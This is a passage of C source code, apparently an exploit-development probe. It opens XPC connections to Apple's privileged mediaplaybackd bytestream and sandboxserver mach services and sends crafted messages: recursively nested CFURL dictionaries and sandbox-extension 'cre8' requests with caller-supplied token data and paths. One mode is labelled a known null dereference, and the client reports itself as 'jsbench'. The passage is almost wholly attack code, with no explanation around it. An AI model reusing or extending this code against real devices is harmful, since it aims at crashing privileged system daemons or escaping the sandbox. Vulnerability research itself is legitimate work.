    typedef xpc_object_t (*CreateXPC)(CFTypeRef);
    CreateURL makeURL = (CreateURL)dlsym(cf, "CFURLCreateFromFileSystemRepresentation");
    CreateXPC makeXPC = (CreateXPC)dlsym(cf, "_CFXPCCreateXPCObjectFromCFObject");
    if (!basic || !originBegin || !recipientCreate || !originComplete || !makeURL || !makeXPC) {
        say("missing symbol");
        goto cleanup;
    }

    typedef xpc_connection_t (*B27CreateMachService)(const char *name, dispatch_queue_t queue, uint64_t flags);
    B27CreateMachService b27create = (B27CreateMachService)dlsym(RTLD_DEFAULT, "xpc_connection_create_mach_service");
    if (!b27create) { say("no create"); goto cleanup; }
    connection = b27create("com.apple.coremedia.mediaplaybackd.bytestream.xpc", NULL, 0);
    if (!connection) { say("no connection"); goto cleanup; }
    xpc_connection_set_event_handler(connection, ^(xpc_object_t event) { (void)event; });
    xpc_connection_resume(connection);

    if (basic(0x2e727031, 0, &message1) != 0 || !message1) { say("no rp1"); goto cleanup; }
    const char *kind1 = "?";
    reply1 = send_with_reply(connection, message1, &kind1);
    if (!reply1 || xpc_get_type(reply1) != XPC_TYPE_DICTIONARY) { say("handshake failed %s", kind1); goto cleanup; }
    if (basic(0x2e727032, 0, &message2) == 0 && message2) {
        void *recipient = NULL;
        recipientCreate(reply1, message2, "mconf", &recipient);
        const char *kind2 = "?";
        xpc_object_t reply2 = send_with_reply(connection, message2, &kind2);
        if (reply2) xpc_release(reply2);
    }
    if (basic(0x2e6f7267, 0, &org) == 0 && org) {
        originBegin(org);
        const char *kind3 = "?";
        xpc_object_t reply3 = send_with_reply(connection, org, &kind3);
        if (reply3) {
            if (xpc_get_type(reply3) == XPC_TYPE_DICTIONARY) {
                void *origin = NULL;
                originComplete(reply3, &origin);
            }
            xpc_release(reply3);
        }
    }
    if (basic(0x4375726c, 0, &curl) != 0 || !curl) { say("no Curl"); goto cleanup; }

    url = makeURL(NULL, (const UInt8 *)templatePath, (CFIndex)strlen(templatePath), false);
    xpc_object_t templateWire = url ? makeXPC(url) : NULL;
    if (!templateWire) { say("no template"); goto cleanup; }

    if (depth <= 0) {
        crafted = b27_url_dict_from_template(templateWire, string);
    } else {
        xpc_object_t previous = b27_url_dict_from_template(templateWire, string);
        for (int i = 0; i < depth; i++) {
            xpc_object_t next = xpc_dictionary_create(NULL, NULL, 0);
            xpc_object_t magic = xpc_dictionary_get_value(templateWire, "com.apple.CFURL.magic");
            if (magic) xpc_dictionary_set_value(next, "com.apple.CFURL.magic", magic);
            xpc_dictionary_set_value(next, "com.apple.CFURL.base", previous);
            xpc_dictionary_set_string(next, "com.apple.CFURL.string", "rel");
            xpc_release(previous);
            previous = next;
        }
        crafted = previous;
    }
    xpc_release(templateWire);

    xpc_dictionary_set_value(curl, "CreationURL", crafted);
    xpc_dictionary_set_uint64(curl, "FileOpenOptions", 0);
    say("custom string=%s depth=%d", string ? string : "(none)", depth);

    const char *kind4 = "?";
    reply4 = send_with_reply(connection, curl, &kind4);
    say("Curl reply=%s", kind4);
    if (reply4 && xpc_get_type(reply4) == XPC_TYPE_DICTIONARY) {
        int64_t error = xpc_dictionary_get_int64(reply4, ".ErrorReturn");
        say("reply dictionary error=%lld details=%d", (long long)error,
            xpc_dictionary_get_value(reply4, "ByteStreamDetails") != NULL);
    } else if (reply4 && xpc_get_type(reply4) == XPC_TYPE_ERROR) {
        say("reply error");
    } else {
        say("NO REPLY");
    }

cleanup:
    if (crafted) xpc_release(crafted);
    if (url) CFRelease(url);
    if (reply4) xpc_release(reply4);
    if (curl) xpc_release(curl);
    if (org) xpc_release(org);
    if (message2) xpc_release(message2);
    if (reply1) xpc_release(reply1);
    if (message1) xpc_release(message1);
    if (connection) { xpc_connection_cancel(connection); xpc_release(connection); }
    return strdup(g_report);
}


// ---------------------------------------------------------------------------
// sandboxserver: handshake with .Operation "png", then a "cre8" message whose
// ExtensionTokenData and ExtensionPath are parsed by the privileged daemon.
// ---------------------------------------------------------------------------

static xpc_connection_t b27_sandbox_connection(void) {
    typedef xpc_connection_t (*CreateMachService)(const char *name, dispatch_queue_t queue, uint64_t flags);
    CreateMachService create = (CreateMachService)dlsym(RTLD_DEFAULT, "xpc_connection_create_mach_service");
    if (!create) return NULL;
    xpc_connection_t connection = create("com.apple.coremedia.mediaplaybackd.sandboxserver.xpc", NULL, 0);
    if (!connection) return NULL;
    xpc_connection_set_event_handler(connection, ^(xpc_object_t event) { (void)event; });
    xpc_connection_resume(connection);
    return connection;
}

// mode 0: cre8 without ExtensionTokenData (known null dereference)
// mode 1: cre8 with data and path
// mode 2: cre8 with data only
char *b27_sandbox_probe(const uint8_t *data, int dataLen, const char *extensionPath, int mode) {
    g_used = 0;
    g_report[0] = 0;

    xpc_connection_t connection = b27_sandbox_connection();
    if (!connection) { say("no connection"); return strdup(g_report); }

    xpc_object_t hello = xpc_dictionary_create(NULL, NULL, 0);
    xpc_dictionary_set_uint64(hello, ".Operation", 0x2e706e67u);
    xpc_dictionary_set_string(hello, ".ProcessName", "jsbench");
    const char *kind = "?";
    xpc_object_t helloReply = send_with_reply(connection, hello, &kind);
    xpc_release(hello);
    say("hello reply=%s", kind);
    uint64_t token = 0;
    if (helloReply && xpc_get_type(helloReply) == XPC_TYPE_DICTIONARY) {
        token = xpc_dictionary_get_uint64(helloReply, ".Token");
        say("token=%llu", (unsigned long long)token);
        xpc_release(helloReply);
    } else {
        if (helloReply) xpc_release(helloReply);
        say("no token");
        xpc_connection_cancel(connection);
        xpc_release(connection);
        return strdup(g_report);
    }

    xpc_object_t create = xpc_dictionary_create(NULL, NULL, 0);
    xpc_dictionary_set_uint64(create, ".Operation", 0x63726538u);
    xpc_dictionary_set_uint64(create, ".Token", token);
    if (mode != 0 && data && dataLen >= 0) {
        xpc_dictionary_set_data(create, "ExtensionTokenData", data, (size_t)dataLen);
    }
    if ((mode == 1) && extensionPath) {
        xpc_dictionary_set_string(create, "ExtensionPath", extensionPath);
    }
    const char *kind2 = "?";
    xpc_object_t reply = send_with_reply(connection, create, &kind2);
    xpc_release(create);
    say("cre8 reply=%s", kind2);
    if (reply) {
        if (xpc_get_type(reply) == XPC_TYPE_DICTIONARY) {
            int64_t error = xpc_dictionary_get_int64(reply, ".ErrorReturn");
            say("dict error=%lld", (long long)error);
        }
        xpc_release(reply);
    } else {
        say("NO REPLY");
    }
    xpc_connection_cancel(connection);
    xpc_release(connection);
    return strdup(g_report);
}
